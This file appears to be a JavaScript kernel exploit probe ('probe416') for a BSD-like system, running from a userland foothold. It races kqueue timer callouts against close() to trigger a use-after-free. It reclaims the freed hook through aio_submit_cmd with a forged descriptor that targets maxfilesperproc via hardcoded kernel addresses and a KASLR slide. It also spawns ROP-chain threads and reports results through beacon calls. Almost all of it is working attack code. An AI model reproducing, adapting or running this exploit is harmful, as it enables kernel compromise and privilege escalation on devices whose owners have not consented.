// probe416 — let the victim callout fire before close — pre-init the AIO context before freeing hooks — AIO reclaim + 8 tickler threads on the decoy queue.
//
// Ticklers block in kevent(kqDecoy, ev, 1, NULL) and loop. Each decoy expiry
// wakes one, so the worker's decoy drain is much slower and the victim task
// stays queued when close(kqVictim) frees its hook and aio_submit_cmd reclaims
// it.  Descriptor maps to the hook (+0x48 next=0, +0x50=128, +0x58=thunk,
// +0x60=maxfilesperproc+slide).
const SYS = { kqueue: 362, kevent: 363, close: 6, aio_submit_cmd: 669, nanosleep: 240, poll: 209 };
const KD = 1024, NTICK = 8;
const P416_THUNK0 = 0xffffffff80472868n, P416_MAXF0 = 0xffffffff83b60428n;
const P416_SLIDE = 0x5e220000n;
const P416_BIG = 129;
let decCh = 0, vicCh = 0, tsPast = 0, desc = 0, out = 0, pbig = 0, sleep50 = 0, sleepV = 0;
let kqDecoy = -1, kqVictim = -1;
let armDec = -2, armVic = -2, closeVic = -2, aio = -2, post129 = -2, post129e = -1, late129 = -2;
const tick = [];
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillPast(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function buildDesc() {
  for (let i = 0; i < 0x78; i++) write8(desc + i, 0);
  const thunk = P416_THUNK0 + P416_SLIDE;
  const target = P416_MAXF0 + P416_SLIDE;
  write32(desc + 0x00, 0);
  write32(desc + 0x20, 0xffffffff);
  write32(desc + 0x28, 0);
  write32(desc + 0x48, 0);
  write32(desc + 0x50, 128);
  write64(desc + 0x58, thunk);
  write64(desc + 0x60, target);
  write32(desc + 0x68, 0);
  write32(desc + 0x70, 0xffffffff);
}
function buildBig() {
  for (let i = 0; i < P416_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function makeTick(t) {
  const st = malloc(0x800);
  const param = malloc(0x68);
  const tl = malloc(0x40); const ct = malloc(8); const pt = malloc(8);
  const evbuf = malloc(0x20);
  const hH = st + 0x400;
  const hb = [];
  hb.push(t.pop_rax); hb.push(t.ret);
  const loop = hb.length;
  hb.push(t.pop_rax); hb.push(SYS.kevent);
  hb.push(t.pop_rdi); hb.push(kqDecoy);
  hb.push(t.pop_rsi); hb.push(0);
  hb.push(t.pop_rdx); hb.push(0);
  hb.push(t.pop_rcx); hb.push(evbuf);
  hb.push(t.pop_r8); hb.push(1);
  hb.push(t.pop_r9); hb.push(0); // NULL timeout: block
  hb.push(t.syscall_wrapper);
  hb.push(t.pop_rsp); hb.push(hH + loop * 8);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(param + 0x00, t.pop_rax);
  write64(param + 0x10, st);
  write64(param + 0x18, 0x400);
  write64(param + 0x20, tl);
  write64(param + 0x30, ct);
  write64(param + 0x38, pt);
  tick.push(param);
}
function poc_prepare() {
  decCh = malloc(KD * 0x20);
  vicCh = malloc(0x20);
  tsPast = malloc(16);
  desc = malloc(0x78);
  out = malloc(16);
  sleep50 = malloc(16);
  sleepV = malloc(16);
  pbig = malloc(P416_BIG * 8);
  setTs(tsPast, -1, 0n);
  fillPast(decCh, KD, 0x1000, tsPast);
  fillPast(vicCh, 1, 0x7000, tsPast);
  write64(sleep50, 0n); write64(sleep50 + 8, 50000n);
  write64(sleepV, 0n); write64(sleepV + 8, 200000n);
  buildDesc();
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqDecoy' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqVictim' },
    { rax: SYS.aio_submit_cmd, address: t.syscall_wrapper, args: [0x1001, desc, 3, 1, out], tag: 'aioPre' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    buildDesc();
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    if (tick.length === 0) for (let k = 0; k < NTICK; k++) makeTick(t);
    const plan = [];
    for (let k = 0; k < NTICK; k++) plan.push({ address: thrNew, args: [tick[k], 0x68], tag: 'tick' + k });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqDecoy, decCh, KD, 0, 0, 0], tag: 'armDec' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep50, 0], tag: 'sleep' });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqVictim, vicCh, 1, 0, 0, 0], tag: 'armVic' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleepV, 0], tag: 'sleepV' });
    plan.push({ rax: SYS.close, address: t.syscall_wrapper, args: [kqVictim], tag: 'closeVic' });
    plan.push({ rax: SYS.aio_submit_cmd, address: t.syscall_wrapper, args: [0x1001, desc, 3, 1, out], tag: 'aio' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 2) {
    buildBig();
    return [{ rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P416_BIG, 0], tag: 'post129' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  buildBig();
  return [{ rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P416_BIG, 0], tag: 'late129' },
          { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) { kqDecoy = num(v[1]); kqVictim = num(v[2]); return false; }
  if (R === 1) {
    armDec = num(v[NTICK + 1]); armVic = num(v[NTICK + 3]); closeVic = num(v[NTICK + 5]); aio = num(v[NTICK + 6]);
    beacon('P416B', `armDec=${armDec}|armVic=${armVic}|close=${closeVic}|aio=${aio}|kq=${kqDecoy},${kqVictim}`);
    return false;
  }
  if (R === 2) {
    post129 = num(v[1]);
    const ep = v[2]; if (ep !== null && ep !== undefined) post129e = errnoAt(ep);
    beacon('P416P', `post129=${post129}/${post129e}`);
    return false;
  }
  late129 = num(v[1]);
  beacon('P416LATE', `late129=${late129}`);
  return false;
}
function poc_finish() {
  beacon('P416', `armDec=${armDec}|armVic=${armVic}|close=${closeVic}|aio=${aio}|post129=${post129}/${post129e}|late=${late129}`);
}
